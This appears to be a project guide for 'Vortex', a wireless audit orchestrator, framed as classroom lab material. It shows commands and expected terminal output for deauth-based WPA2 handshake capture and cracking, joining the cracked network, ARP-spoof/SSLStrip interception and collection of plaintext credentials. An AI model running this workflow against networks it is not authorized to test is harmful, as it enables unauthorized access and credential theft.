# 🌪️ VORTEX FRAMEWORK: WORKFLOW & EXECUTION GUIDE
### Comprehensive End-to-End Operational Manual with Expected Terminal Outputs

> **Online Demo-Only Edition:** https://vortex-framework.vercel.app (safe browser simulation with **Simple Guide** for beginners & **Full Lab** mode for lectures)
> **Real Tool Download:** https://github.com/phantomsujal/vortex-framework (`git clone https://github.com/phantomsujal/vortex-framework.git && cd vortex-framework && sudo ./setup.sh`)
> **Classroom Lesson Plans:** [documentation/TEACHING_GUIDE.md](documentation/TEACHING_GUIDE.md)

---

## 📖 Executive Summary

The **Vortex Framework** is an automated wireless audit and network traffic analysis orchestrator. It streamlines the transition from Layer 2 802.11 reconnaissance to Layer 3/4 packet dissection.

This document details the **execution workflows**, **operator decision points**, and **exact terminal outputs** produced at each stage of the audit lifecycle.

---

## 🗺️ Architectural Workflow Map

```mermaid
graph TD
    A[Start: sudo ./vortex_orchestrator.sh] --> B[Stage 1: Environment & Hardware Audit]
    B --> C{Select Audit Workflow}
    
    C -->|Workflow 1| D[Workflow 1: Full Automated Pipeline]
    C -->|Workflow 2| E[Workflow 2: Direct Network Traffic Analysis]
    C -->|Workflow 3| F[Workflow 3: Wi-Fi Reconnaissance Only]
    C -->|Workflow 4| G[Workflow 4: Instant Wireshark Terminal Dissector]

    subgraph "Full Pipeline Lifecycle"
        D --> D1[Stage 2: Wifite Target Acquisition]
        D1 --> D2[Stage 3A: Credential Extraction]
        D2 --> D3[Stage 3B: Monitor Mode Teardown]
        D3 --> D4[Stage 3C: DHCP Authentication to AP]
        D4 --> H[Stage 4: Post-Exploitation & Traffic Analysis]
    end

    E --> H
    G --> I[Wireshark Live Packet Stream]
    F --> J[Save Handshakes to workspace/handshakes/]

    subgraph "Stage 4 Profiles"
        H --> H1[Profile 1: Wireshark Live Stream]
        H --> H2[Profile 2: Full MITM & Harvester]
        H --> H3[Profile 3: Passive Network Dissector]
        H --> H4[Profile 4: Clean Bettercap REPL]
        H --> H5[Profile 5: Wireshark GUI]
    end
```

---

## 🚀 Use Case 1: Full Automated Pipeline (End-to-End Audit)

### Scenario
An instructor or cybersecurity student is conducting an authorized audit on a lab wireless access point. They need to capture the 4-way handshake, extract the network key, associate with the target, acquire an IP lease, and inspect traffic flow without being spammed by raw packet flood.

### Step 1: Framework Launch & Stage 1 Environment Audit

**Command:**
```bash
sudo ./vortex_orchestrator.sh
```

**Expected Terminal Output:**
```text
  ╔══════════════════════════════════════════════════════════════════════╗
  ║                                                                      ║
  ║         🌪️   T H E   V O R T E X   F R A M E W O R K   🌪️          ║
  ║                                                                      ║
  ║    Automated Wireless Audit Orchestrator  •  Modular Shell Engine    ║
  ║    Wi-Fi Recon  •  Wireshark Traffic Stream  •  Bettercap MITM       ║
  ╚══════════════════════════════════════════════════════════════════════╝

  ╔══════════════════════════════════════════════════════════════════════╗
  ║  STAGE 1  : ENVIRONMENT VALIDATION & HARDWARE PROFILING                 ║
  ╚══════════════════════════════════════════════════════════════════════╝

[+] Privilege check passed (running as root / EUID 0).

[*] Auditing runtime dependencies...
  [+] OK (Core)        : wifite
  [+] OK (Core)        : bettercap
  [+] OK (Core)        : nmcli
  [+] OK (Core)        : iw
  [+] OK (Core)        : airmon-ng
  [+] OK (Core)        : python3
  [+] OK (Enhancement) : tshark
  [+] OK (Enhancement) : wireshark
  [+] All core dependencies satisfied.

[*] Auditing password cracking dictionary...
[+] Wordlist verified: /usr/share/wordlists/rockyou.txt

[*] Profiling system network hardware & adapters...
[+] Wireless hardware detected:
    • wlan0  [mode: managed]  [IP: 10.12.71.114/24]
```

---

### Step 2: Workflow Selection

**Prompt:**
```text
  ╔══════════════════════════════════════════════════════════════════════╗
  ║                    SELECT AUDIT & LAB WORKFLOW                       ║
  ╚══════════════════════════════════════════════════════════════════════╝
  [1] Full Automated Pipeline           — L2 Wi-Fi Crack → L3 Reconnect → L4 Traffic Audit
  [2] Direct Network Traffic Analysis   — Use active connection (Wi-Fi/Ethernet) for Traffic & MITM
  [3] Wi-Fi Reconnaissance & Capture    — Wifite Only (PMKID & WPA2 Handshake capture)
  [4] Wireshark Live Packet Dissector   — Instant real-time colorized terminal packet stream

  [?] Select execution workflow [1-4, default: 2]: 1
```

**Operator Action:** Enter `1` and press `Enter`.

---

### Step 3: Stage 2 — Wireless Target Acquisition (Wifite)

Vortex halts background network managers, starts monitor mode (`wlan0mon`), and invokes Wifite.

**Expected Terminal Output:**
```text
[*] Target Wireless Interface Selection:
    • wlan0
  [?] Choose wireless interface [default: wlan0]: wlan0
[+] Interface locked: wlan0

  ╔══════════════════════════════════════════════════════════════════════╗
  ║  STAGE 2  : AUTOMATED WIRELESS TARGET ACQUISITION (LAYER 2)          ║
  ╚══════════════════════════════════════════════════════════════════════╝

[*] Killing processes that block monitor mode...
    killed: wpa_supplicant
    stopped: NetworkManager
[+] Interface cleared.

[*] Starting monitor mode on: wlan0
[+] Monitor interface ready: wlan0mon

  ┌──────────────────────────────────────────────┐
  │  Wifite is starting. It will:                 │
  │  • Scan all channels for networks             │
  │  • List them — press Ctrl+C to stop scanning  │
  │  • Ask you to select a target by number       │
  │  • Run WPS / PMKID / Handshake attacks        │
  │  • Crack password with the wordlist           │
  └──────────────────────────────────────────────┘

  Monitor interface : wlan0mon
  Handshake dir     : ./workspace/handshakes
  Wordlist          : /usr/share/wordlists/rockyou.txt
```

**Wifite Interactive Screen:**
```text
   NUM                      ESSID   CH  ENCR  POWER  WPS?  CLIENT
   ---  -------------------------  ---  ----  -----  ----  ------
     1                Lab_Guest_AP    6   WPA2   65db    no       2
     2                 CorpHQ_Test   11   WPA2   42db    no       1

  [+] Select target(s) (1-2) or 'all': 1
  [+] Attacking Lab_Guest_AP (00:11:22:33:44:55)
  [+] Sending deauth to broadcast... captured handshake!
  [+] Cracking WPA Handshake with rockyou.txt...
  [+] Cracked Lab_Guest_AP (Key: Summer2026!)
```

---

### Step 4: Stage 3 — Credential Parsing, Teardown & DHCP Connect

Vortex parses the credential database, tears down monitor mode, restarts NetworkManager, authenticates to the AP, and requests an IP lease.

**Expected Terminal Output:**
```text
  ╔══════════════════════════════════════════════════════════════════════╗
  ║  STAGE 3  : STREAM PARSING & DHCP LEASE ACQUISITION                  ║
  ╚══════════════════════════════════════════════════════════════════════╝

[*] Stage 3.1 — Extracting cracked credentials from logs...
[*] Parsing wifite credential database: ./workspace/cracked.txt
[+] Credentials successfully recovered:
    Target SSID : Lab_Guest_AP
    Passphrase  : Summer2026!

[*] Restoring network stack and interface to managed mode...
[*] Halting monitor interface: wlan0mon
[+] airmon-ng released wlan0mon
[*] Setting wlan0 to managed mode...
[+] wlan0 set to managed mode.
[*] Restarting NetworkManager daemon...
[+] NetworkManager restarted.
[*] Waiting 3s for network stack to stabilize...
[+] ✓ Interface wlan0 is back online in managed mode.

[*] Connecting wlan0 to SSID: Lab_Guest_AP
[*] Scanning for target AP broadcast (3s)...
[*] Initiating WPA2 handshake authentication...
[+] Layer 2 link established to Lab_Guest_AP.
[*] Requesting DHCP lease from gateway (timeout: 30s)...
[+] DHCP lease confirmed: 192.168.1.105 assigned to wlan0

  ╔══════════════════════════════════════════════════════════════════════╗
  ║  NETWORK CONFIGURATION : wlan0                                       ║
  ╚══════════════════════════════════════════════════════════════════════╝
    Interface   : wlan0
    MAC Address : 20:c1:9b:0b:5e:8d
    IP Address  : 192.168.1.105/24
    Gateway     : 192.168.1.1
    DNS Servers : 192.168.1.1 8.8.8.8
  ──────────────────────────────────────────────────────────────────────
```

---

### Step 5: Stage 4 — Wireshark Live Traffic Dissection

**Prompt:**
```text
  ╔══════════════════════════════════════════════════════════════════════╗
  ║          STAGE 4: POST-EXPLOITATION & TRAFFIC ANALYSIS               ║
  ╚══════════════════════════════════════════════════════════════════════╝
  [1] Wireshark Live Traffic Inspector  — Clean, colorized real-time packet stream (No spam)
  [2] Full MITM Operation & Harvester   — ARP Spoof + SSLStrip + Live Intercept Stream
  [3] Passive Network Dissector         — Background host discovery + Wireshark Stream
  [4] Bettercap Interactive Console     — Clean REPL with student cheatsheet (Spam filtered)
  [5] Launch Wireshark GUI              — Desktop Graphical Packet Analyzer

  [#] Select operations profile [1-5, default: 1]: 1
```

**Operator Action:** Enter `1` and press `Enter`.

**Expected Real-Time Terminal View:**
```text
╔══════════════════════════════════════════════════════════════════════════════════════════════════════════════════════╗
║   🦈 VORTEX WIRESHARK LIVE TRAFFIC DISSECTOR 
║  Interface: wlan0  |  Engine: TShark 4.6  |  Capture: LIVE
║  Keys: [p/Space] Pause/Resume  |  [f] Filter  |  [c] Clear  |  [w] Open Wireshark GUI  |  [q] Quit
╠══════════════════════════════════════════════════════════════════════════════════════════════════════════════════════╣
║ NO.    TIME (s)     SOURCE                   DESTINATION              PROTO      LEN  INFO / SUMMARY      
╠──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────╣
  1      0.000000000  192.168.1.105            192.168.1.1              DNS         74  Standard query 0x24a1 A example.com
  2      0.004128912  192.168.1.1              192.168.1.105            DNS         90  Standard query response 93.184.216.34
  3      0.012589011  192.168.1.105            93.184.216.34            TCP         74  54312 → 80 [SYN] Seq=0 Win=64240
  4      0.021004812  93.184.216.34            192.168.1.105            TCP         74  80 → 54312 [SYN, ACK] Seq=0 Ack=1
  5      0.021200194  192.168.1.105            93.184.216.34            HTTP       142  GET /login.html HTTP/1.1
  6      0.038102914  192.168.1.1              192.168.1.105            ARP         42  Who has 192.168.1.105? Tell 192.168.1.1
╚──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────╝
  [Pkts: 184 | 22.4 pkt/s] [DNS: 18 | HTTP: 12 | TLS: 96 | ARP: 14 | TCP: 38 | UDP: 6]
```

**Hotkeys demonstrated:**
* Press **`p`**: Dissector pauses (`** CAPTURE PAUSED **`). Students can inspect packet numbers and headers.
* Press **`f`**: Prompt appears: `[?] Quick Protocol Filter: dns`. The stream displays only DNS queries and answers.
* Press **`q`**: Closes the stream and prints the extraction summary.

**Final Session Summary Output:**
```text
  ╔══════════════════════════════════════════════════════════════════════╗
  ║                SESSION DATA & EXTRACTION SUMMARY                     ║
  ╚══════════════════════════════════════════════════════════════════════╝
  [+] Packet Capture File : ./workspace/logs/vortex_capture.pcap (482K, 312 packets)
  [*] Plaintext Credentials: None intercepted in this session
  [*] Active Subnet Endpoints Discovered:
      • 192.168.1.1      [00:11:22:33:44:55] dev wlan0
      • 192.168.1.102    [a4:b2:c1:d3:e5:f6] dev wlan0
  ╚══════════════════════════════════════════════════════════════════════╝

  ╔══════════════════════════════════════════════════════════════════════╗
  ║                     VORTEX FRAMEWORK — SESSION END                  ║
  ╚══════════════════════════════════════════════════════════════════════╝
  Logs Directory : ./workspace/logs
  PCAP Dump      : ./workspace/logs/vortex_capture.pcap
  Handshakes     : ./workspace/handshakes
```

---

## 🎓 Use Case 2: Direct Network Traffic Analysis (Instructor Demonstration)

### Scenario
An instructor wants to demonstrate network protocol behavior in a lab where computers are already connected via Ethernet (`eth0`) or Wi-Fi (`wlan0`). They do not need to crack any Wi-Fi passphrases.

### Operator Actions:
1. Run `sudo ./vortex_orchestrator.sh`.
2. At the menu, enter `2` (**Direct Network Traffic Analysis**).
3. Vortex detects the active IP and presents available adapters:
   ```text
   [*] Available network interfaces:
       • wlan0  [IP: 10.12.71.114/24]
     [?] Select network interface [default: wlan0]: wlan0
   ```
4. Press `Enter`.
5. Select Profile `[1]` (**Wireshark Live Traffic Inspector**).
6. Traffic streams immediately with zero setup time.

---

## 🛡️ Use Case 3: Clean Bettercap Interactive REPL

### Scenario
A student is practicing Bettercap commands directly in the REPL terminal. Previously, `net.sniff.verbose true` dumped thousands of raw lines across the prompt.

### Operator Actions & Output:
1. In Stage 4, select Profile `[4]` (**Bettercap Interactive Console**).
2. Vortex displays the educational cheatsheet and starts Bettercap:
```text
  ╔══════════════════════════════════════════════════════════════════════╗
  ║         🎓 BETTERCAP INTERACTIVE COMMAND CHEATSHEET 🎓                ║
  ╚══════════════════════════════════════════════════════════════════════╝
  net.show             — View all active network hosts, IPs, and MAC vendors
  net.probe on / off   — Toggle active subnet host discovery
  arp.spoof on / off   — Toggle ARP cache poisoning MITM attack
  http.proxy on / off  — Toggle HTTP proxy and SSLStrip inspection
  events.show [N]      — Print the last N discovered security/credential events
  ticker on / off      — Toggle real-time auto-refresh dashboard
  help [module]        — Display interactive documentation for any command
  exit / quit          — Restore ARP tables and return cleanly to Vortex

  [+] Tip: Verbose raw packet flood has been silenced for maximum clarity.
  [+] All packets are still continuously written to vortex_capture.pcap.

[+] Starting Bettercap interactive session...
[!] Type 'exit' or press Ctrl+C to return to Vortex.

10.12.71.0/24 > net.show
```
3. The prompt `10.12.71.0/24 >` remains clean, stationary, and fully responsive.

---

## 🛠️ Troubleshooting & Resilient Error Handling Matrix

| Situation | Framework Behavior & Solution |
| :--- | :--- |
| **Non-root invocation (`./vortex_orchestrator.sh`)** | Cleanly detects `EUID != 0` and exits with: `[-] CRITICAL: Root privileges are required. Re-run with: sudo ./vortex_orchestrator.sh`. |
| **No wireless card present (VM / Ethernet)** | `env_check.sh` detects standard network adapters (`eth0`, `enp*`) and enables Workflow `[2]` and `[4]`. Only prompts warning if the user attempts Layer 2 Wi-Fi attacks. |
| **Wordlist `rockyou.txt` is gzipped** | Automatically checks for `rockyou.txt.gz` and extracts it to `/tmp/rockyou.txt` or falls back to `/usr/share/wordlists/fasttrack.txt`. |
| **Wifite aborted or password not in wordlist** | Does NOT crash. Displays recovery menu: `[1] Enter SSID & pass manually`, `[2] Use active connection directly`, `[3] Exit cleanly`. |
| **Abrupt interrupt (`Ctrl+C` / SIGINT)** | Signal trap calls `teardown_monitor_mode`, halts `airmon-ng`, restores original interface to managed mode, and restarts NetworkManager before exiting. |
| **Bettercap background PID on exit** | In MITM mode, Bettercap is sent `SIGINT` so its internal cleanup routine runs, un-poisoning victim ARP caches and restoring standard gateway routing. |

---

## 📂 Output Artifacts Reference

* **Handshake Captures**: Stored in `./workspace/handshakes/` (`.cap`, `.pcap`, `.22000` PMKID hashes).
* **Traffic Dumps**: Stored in `./workspace/logs/vortex_capture.pcap`. Compatible with Wireshark, TShark, NetworkMiner, and Zeek.
* **Credential Harvest**: Stored in `./workspace/logs/captured_credentials.txt` containing timestamped plaintext passwords and HTTP basic authentication tokens.
